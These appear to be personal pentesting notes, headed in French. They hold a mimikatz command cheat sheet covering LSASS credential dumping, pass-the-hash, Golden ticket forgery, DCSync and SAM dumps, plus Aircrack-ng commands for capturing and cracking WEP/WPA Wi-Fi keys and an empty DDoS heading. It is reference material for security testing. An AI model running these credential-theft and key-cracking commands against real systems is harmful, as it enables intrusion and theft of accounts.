Commentaire : 
balise zero-md dans un fichier HTML

Utliser GitHub avec Wikipedia pour héberger les markdown - public en lecture


# OUTILS DE PENTESTING


1. ## mimikatz

### MODULES

#### standard
This is the main module of mimikatz, it contains quick commands to operate with the tool. For this particular one, no need to prefix command by the module name (but it works too), eg: exit is the same as standard:­:exit.
privilege. This module provides some commands to manipulate privilege on mimikatz process.

#### crypto
This module, one of the oldest, plays with CryptoAPI functions. Basically it's a little certutil that benefit of token impersonation, patch legacy CryptoAPI functions and patch CNG key isolation service.

::capi

crypto::cng

crypto::certificates /export

crypto::certificates /export /systemstore:CERT_SYSTEM_STORE_LOCAL_MACHINE

crypto::keys /export

crypto::keys /machine /export


#### sekurlsa
This module extracts passwords, keys, pin codes, tickets from the memory of lsass (Local Security Authority Subsystem Service)

sekurlsa::logonpasswords

sekurlsa::logonPasswords full

sekurlsa::tickets /export

sekurlsa::pth /user:Administrateur /domain:winxp /ntlm:f193d757b4d487ab7e5a3743f038f713 /run:cmd


#### kerberos
This module can be used without any privilege. It permits to play with official Microsoft Kerberos API and to create offline 'Golden tickets', free, long duration TGT tickets for any users

kerberos::list /export

kerberos::ptt c:\chocolate.kirbi

kerberos::golden /admin:administrateur /domain:chocolate.local /sid:S-1-5-21-130452501-2365100805-3685010670 /krbtgt:310b643c5316c8c3c70a10cfb17e2e31 /ticket:chocolate.kirbi


#### lsadump
This module interacts with the Windows Local Security Authority (LSA) to extract creden­tials. Most of these commands require either debug rights (privlege­::debug) or local System. By default, the Administrators group has Debug rights. Debug still has to be “activ­ated” by running “privi­leg­e::­debug”.

lsadump::sam

lsadump::secrets

lsadump::cache

token::revert

lsadump::dcsync /user:domain\krbtgt /domain:lab.local


#### vault
This module dumps passwords saved in the Windows Vault.

vault::cred

vault::list

token::elevate

vault::cred

vault::list


#### token
This module deals with the Windows tokens (who does not really like elevating to NT AUTHORITY\ SYSTEM).

#### event
This module deals with the Windows Event logs (to clear footprints after compromise).

#### ts
This module deals with the Terminal Services. It can be an altern­ative for getting clear-text passwords.

#### process
This module deals with Windows processes. It can also be used for process injection and parent process spoofing.

#### service
This module can interact with Windows services plus installing the mimika­tzsvc service.

#### net
some functi­ona­lities in this module are similar to the Windows net commands. Enumerating sessions and servers configured with different types of Kerberos delegations is also included.

#### misc
This module is kind of a catch-all for commands that don’t quite fit elsewhere. The most well known commands in this module are MISC::­AddSID, MISC::­MemSSP, and MISC::­Skeleton.




### CRYPTO


#### providers
This command list all providers: CryptoAPI, then CNG if available (NT 6).

#### stores
This command lists logical store in a system store.

#### sc
This command lists smartc­ard­/token reader(s) on, or deported to, the system. When the CSP is available, it tries to list keys on the smartcard.

#### scauth
This command creates a client certificate for smartcard authentication, signed by a Certificate Authority

#### certificates
This command lists certificates and properties of theirs keys. It can export certificates too.

#### keys
This command lists keys, by provider. It can export keys too.

#### capi
This patch modify a CryptoAPI function, in the mimikatz process, in order to make unexportable keys, exportable (no specifig right other than access to the private key is needed) This is only useful when the keys provider is one of: Microsoft Base Crypto­graphic Provider v1.0, Microsoft Enhanced Crypto­graphic Provider v1.0, Microsoft Enhanced RSA and AES Crypto­graphic Provider, Microsoft RSA SChannel Crypto­graphic Provider, Microsoft Strong Crypto­graphic Provider

#### cng
This patch modify KeyIso service, in LSASS process, in order to make unexpo­rtable keys, export­able. This is only useful when the keys provider is Microsoft Software Key Storage Provider (you do not need to patch CNG for other provid­ers).


# DDoS tools 

2. ## Hping3

###




# WIFI HACKING

3. ## Aircrack 

### Linux Basics

**pwd** Specifies your current directory

**ls** List contents of the current directory

**rm *words.txt*** removes the file words.txt

**rm -r *folder*** Recursively removes the directory folder

**ctrl+c** End a program

**ifconfig** List network interfaces

**man *application*** Opens the help manual for the specified application


### airmon-ng

**airmon-ng** Show current interfaces

**airmong-ng start *wlan#*** Start monitoring on the specified interface

**airmong-ng start *wlan#*** Stop monitoring on the specified interface

### airodump-ng

**airodump-ng <options> <mon#>**

**airodump-ng -w *prac* mon0** Start a collecton called prac on mon0

**airodump-ng --channel *8* mon0** Start a collecton on channel *8* using mon0

**airodump-ng --output­format *pcap* mon0** Start a collection, outputting to a .pcap file using mon0

 Available formats are: pcap, ivs, csv, csv, gps, kismet and/or netxml
 
**airodump-ng --bssid ##:##:­##:­##:­##:## mon0** Starts collecting on BSSID ##:##:­##:­##:­##:## using mon0

**airodump-ng --essid Redback mon0** Starts collecting on ESSID Redback using mon0

**airodump-ng -a mon0** Starts collecting on mon0 while excluding unasso­ciated clients

### aircrack-ng

**aircrack-ng <op­tio­ns> <.c­ap/.ivs file>**

**aircrack-ng prac.cap** Attemtps to crack the WEP encryption on prac.cap

**aircrack-ng -l passwo­rd.txt prac.cap** Attemtps to crack the WEP encryption on prac.cap and saves it to password.txt

**aircrack-ng -w darkc0­de.lst prac.cap** Attemtps to crack the WPA encryption on prac.cap using the darkc0de.lst dictionary

### airdecap-ng



